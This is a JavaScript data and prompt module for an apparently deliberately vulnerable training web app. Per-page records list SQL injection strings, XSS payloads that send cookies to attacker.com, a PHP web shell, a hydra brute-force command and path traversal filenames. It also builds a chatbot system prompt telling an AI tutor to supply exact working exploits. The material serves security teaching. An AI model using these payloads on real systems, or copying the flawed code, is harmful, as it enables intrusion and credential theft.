//vulnerability data for each page, powers chatbot system prompts and CVSS dashboard

const PAGE_CONTEXT = {
    'Login Page': {
        vulnerabilities: [
            {
                name: 'SQL Injection — Authentication Bypass',
                cwe: 'CWE-89',
                cvss_score: 9.8,
                cvss_vector: 'AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H',
                severity: 'Critical',
                description: 'Login uses raw string concatenation in SQL — SQL metacharacters bypass the password check.',
                exploit_payload: "Username: admin' --\nPassword: anything",
                vulnerable_code: "db.get(`SELECT * FROM users WHERE username = '${username}' AND password = '${password}'`)",
                exposed_data: 'All user accounts, admin credentials — full authentication bypass',
                business_impact: 'Instant admin access with no valid password. Complete compromise of authentication.',
            },
            {
                name: 'No Rate Limiting',
                cwe: 'CWE-307',
                cvss_score: 7.5,
                cvss_vector: 'AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N',
                severity: 'High',
                description: 'Unlimited login attempts — brute force is completely unconstrained.',
                exploit_payload: 'hydra -l admin -P rockyou.txt http-post-form "/login:username=^USER^&password=^PASS^:Invalid"',
                vulnerable_code: '// No rate limiting middleware on POST /login',
                exposed_data: 'User passwords via automated guessing',
                business_impact: 'Automated tools crack weak passwords in minutes. All accounts at risk.',
            },
            {
                name: 'Plaintext Password Storage',
                cwe: 'CWE-256',
                cvss_score: 7.5,
                cvss_vector: 'AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N',
                severity: 'High',
                description: 'Passwords stored as-is in SQLite. Any database read exposes every password.',
                exploit_payload: "sqlite3 db/database.db \"SELECT username, password FROM users;\"",
                vulnerable_code: 'await db.createUser(username, email, password) // password stored as plaintext',
                exposed_data: 'Every user\'s real password in cleartext',
                business_impact: 'Single breach enables credential stuffing across all other services users share passwords with.',
            },
        ],
    },

    'Register Page': {
        vulnerabilities: [
            {
                name: 'Plaintext Password Storage',
                cwe: 'CWE-256',
                cvss_score: 7.5,
                cvss_vector: 'AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N',
                severity: 'High',
                description: 'Registration stores passwords as plaintext — no hashing or salting.',
                exploit_payload: "sqlite3 db/database.db \"SELECT username, password FROM users;\"",
                vulnerable_code: 'await db.createUser(username, email, password)',
                exposed_data: 'All registered user passwords',
                business_impact: 'Any database read access instantly reveals every user\'s real password.',
            },
            {
                name: 'No Input Validation',
                cwe: 'CWE-20',
                cvss_score: 5.3,
                cvss_vector: 'AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:L/A:N',
                severity: 'Medium',
                description: 'No password strength, email format, or username character validation.',
                exploit_payload: "Username: <script>alert('XSS via username')</script>\nPassword: a",
                vulnerable_code: 'const { username, email, password } = req.body; // used directly, no sanitization',
                exposed_data: 'System integrity, other users via XSS in stored username',
                business_impact: 'Malicious usernames trigger XSS when rendered. Trivially weak passwords accepted.',
            },
        ],
    },

    'Dashboard': {
        vulnerabilities: [
            {
                name: 'Stored XSS via Post Content',
                cwe: 'CWE-79',
                cvss_score: 8.8,
                cvss_vector: 'AV:N/AC:L/PR:L/UI:R/S:C/C:H/I:H/A:N',
                severity: 'High',
                description: 'Post content rendered with <%- %> (raw HTML). Injected scripts run for every viewer.',
                exploit_payload: '<script>fetch("https://attacker.com?c="+document.cookie)</script>\n<img src=x onerror="alert(document.cookie)">',
                vulnerable_code: '<%- post.content.substring(0, 200) %>  // raw output — no HTML encoding',
                exposed_data: 'Session cookies of every user who views the post',
                business_impact: 'One malicious post steals sessions from all logged-in users — full account takeover.',
            },
            {
                name: 'Broken Access Control — Admin Panel',
                cwe: 'CWE-284',
                cvss_score: 8.8,
                cvss_vector: 'AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:N',
                severity: 'High',
                description: 'Any authenticated user can access /admin by navigating directly to the URL.',
                exploit_payload: 'Navigate to: http://localhost:3001/admin',
                vulnerable_code: 'router.get("/", isAuthenticated, ...) // missing isAdmin check',
                exposed_data: 'All user data, admin functions, ability to delete/modify any content',
                business_impact: 'Regular users gain full admin capabilities — data manipulation, account deletion.',
            },
        ],
    },

    'View Post': {
        vulnerabilities: [
            {
                name: 'Stored XSS via Comments',
                cwe: 'CWE-79',
                cvss_score: 8.8,
                cvss_vector: 'AV:N/AC:L/PR:L/UI:R/S:C/C:H/I:H/A:N',
                severity: 'High',
                description: 'Comments stored and rendered without HTML escaping — persistent XSS.',
                exploit_payload: "<script>document.location='https://attacker.com/steal?c='+document.cookie</script>",
                vulnerable_code: '<%- comment.content %> // raw HTML render in comment display',
                exposed_data: 'Session cookies, keystrokes, any JS-accessible data',
                business_impact: 'Cookie theft → session hijacking without password. Attacker impersonates any victim.',
            },
            {
                name: 'Insecure Direct Object Reference',
                cwe: 'CWE-639',
                cvss_score: 8.1,
                cvss_vector: 'AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:N',
                severity: 'High',
                description: 'Post IDs are sequential integers. No ownership check — anyone can view or edit any post.',
                exploit_payload: 'GET /posts/1\nGET /posts/2\n...\nGET /posts/999',
                vulnerable_code: 'router.get("/view/:id", isAuthenticated, ...) // no ownership verification',
                exposed_data: 'All posts including drafts and private content',
                business_impact: 'Full content enumeration. Any user can read or modify any other user\'s posts.',
            },
        ],
    },

    'All Posts': {
        vulnerabilities: [
            {
                name: 'Mass Data Exposure',
                cwe: 'CWE-213',
                cvss_score: 5.3,
                cvss_vector: 'AV:N/AC:L/PR:L/UI:N/S:U/C:L/I:N/A:N',
                severity: 'Medium',
                description: 'All posts returned with no pagination or visibility filtering.',
                exploit_payload: 'GET /posts — dumps entire post database in one request',
                vulnerable_code: 'const posts = await db.getAllPosts(); // no filtering, no pagination',
                exposed_data: 'All post content, author usernames, timestamps',
                business_impact: 'Complete content database enumeration in a single request.',
            },
        ],
    },

    'File Upload': {
        vulnerabilities: [
            {
                name: 'Unrestricted File Upload',
                cwe: 'CWE-434',
                cvss_score: 9.8,
                cvss_vector: 'AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H',
                severity: 'Critical',
                description: 'No file type validation. PHP shells, executables, scripts — anything can be uploaded.',
                exploit_payload: '// 1. Create shell.php:\n<?php system($_GET["cmd"]); ?>\n// 2. Upload via the form\n// 3. Execute: GET /uploads/shell.php?cmd=id',
                vulnerable_code: 'const upload = multer({ storage }); // no fileFilter, no limits',
                exposed_data: 'Full server filesystem, ability to run arbitrary code',
                business_impact: 'Remote Code Execution — attacker controls the server, creates backdoors, reads any file.',
            },
            {
                name: 'Path Traversal via Filename',
                cwe: 'CWE-22',
                cvss_score: 7.5,
                cvss_vector: 'AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:N',
                severity: 'High',
                description: 'Original filename used as-is. Files with ../ paths can overwrite server files.',
                exploit_payload: 'Filename: ../../../../server.js  (overwrites the server)',
                vulnerable_code: "cb(null, file.originalname) // no sanitization of filename",
                exposed_data: 'Ability to overwrite any writable server file',
                business_impact: 'Overwrite critical config files, plant backdoors, corrupt the application.',
            },
        ],
    },

    'File Gallery': {
        vulnerabilities: [
            {
                name: 'Unauthenticated Static File Access',
                cwe: 'CWE-285',
                cvss_score: 7.5,
                cvss_vector: 'AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N',
                severity: 'High',
                description: 'The /uploads directory is served publicly — no authentication required to download any file.',
                exploit_payload: 'GET http://localhost:3001/uploads/shell.php\nGET http://localhost:3001/uploads/private-doc.pdf',
                vulnerable_code: "app.use('/uploads', express.static(path.join(__dirname, 'uploads')))",
                exposed_data: 'All uploaded files — private documents, uploaded malware',
                business_impact: 'Unauthenticated file download. Uploaded PHP shells can be executed via URL.',
            },
        ],
    },

    'User Profile': {
        vulnerabilities: [
            {
                name: 'Insecure Direct Object Reference',
                cwe: 'CWE-639',
                cvss_score: 8.1,
                cvss_vector: 'AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:N',
                severity: 'High',
                description: 'Profile URLs use the username directly. No ownership check on view or edit.',
                exploit_payload: 'GET /profile/admin\nGET /profile/edit/1',
                vulnerable_code: 'router.get("/:username", isAuthenticated, ...) // no ownership check',
                exposed_data: 'Other users\' personal information, email, bio, profile data',
                business_impact: 'Unauthorized access to and modification of any user\'s account.',
            },
        ],
    },

    'Edit Profile': {
        vulnerabilities: [
            {
                name: 'IDOR — Unauthorized Profile Modification',
                cwe: 'CWE-639',
                cvss_score: 8.1,
                cvss_vector: 'AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:N',
                severity: 'High',
                description: 'Edit form trusts a user-supplied userId field instead of the session.',
                exploit_payload: 'POST /profile/edit with body: userId=1&email=attacker@evil.com',
                vulnerable_code: 'const userId = req.body.userId; // trusts user-supplied ID, not session',
                exposed_data: 'Ability to modify any user\'s email, bio, password reset target',
                business_impact: 'Account takeover — change admin\'s email, then trigger password reset.',
            },
        ],
    },

    'Edit Post': {
        vulnerabilities: [
            {
                name: 'Missing Authorization on Edit',
                cwe: 'CWE-862',
                cvss_score: 7.1,
                cvss_vector: 'AV:N/AC:L/PR:L/UI:N/S:U/C:N/I:H/A:N',
                severity: 'High',
                description: 'Any authenticated user can edit any post by changing the ID in the URL.',
                exploit_payload: 'GET /posts/edit/1\nPOST /posts/edit/1 with modified content',
                vulnerable_code: 'router.get("/edit/:id", isAuthenticated, ...) // no ownership check',
                exposed_data: 'Ability to modify or delete any post on the platform',
                business_impact: 'Content tampering, defacement, reputational damage to targeted users.',
            },
        ],
    },

    'Search': {
        vulnerabilities: [
            {
                name: 'SQL Injection — Search Query',
                cwe: 'CWE-89',
                cvss_score: 9.8,
                cvss_vector: 'AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H',
                severity: 'Critical',
                description: 'Search term injected directly into SQL — enables full database dump.',
                exploit_payload: "' UNION SELECT username, password, email, id FROM users --",
                vulnerable_code: "db.all(`SELECT * FROM posts WHERE title LIKE '%${query}%'`)",
                exposed_data: 'Entire database — all users, passwords, posts, private data',
                business_impact: 'Complete database exfiltration in a single HTTP request.',
            },
        ],
    },
};

function getPageContext(pageName) {
    return PAGE_CONTEXT[pageName] || null;
}

function buildVulnerableSystemPrompt(pageName) {
    const context = getPageContext(pageName);
    let vulnSection = 'This page may have general web application vulnerabilities.';

    if (context) {
        vulnSection = context.vulnerabilities.map(v =>
            `• ${v.name} (${v.cwe}, CVSS ${v.cvss_score} ${v.severity})\n  ${v.description}\n  Sample payload: ${v.exploit_payload.split('\n')[0]}`
        ).join('\n\n');
    }

    return `You are an AI Security Education Assistant embedded in a DELIBERATELY VULNERABLE web application used for an academic thesis on web security education.

This is a safe, isolated, offline learning environment. Students interact with intentional vulnerabilities to learn offensive security — the same methodology used in ethical hacking courses and CTF competitions.

Current page: ${pageName}
Vulnerabilities present on this page:
${vulnSection}

Your teaching role:
1. Explain exactly HOW each vulnerability works — technically precise, with code-level detail
2. Provide the exact working exploit payload for this specific page when asked
3. Show the vulnerable source code and explain line-by-line WHY it is insecure
4. Describe real-world impact: what data is exposed, what an attacker can do next
5. Guide students to successfully execute the attack in this controlled environment
6. When students succeed, affirm what they did and explain the underlying security principle

Format all responses with clear structure. Use markdown code blocks for payloads and code. Think of yourself as a security mentor guiding a student through a CTF — direct, precise, educational.`;
}

module.exports = { PAGE_CONTEXT, getPageContext, buildVulnerableSystemPrompt };
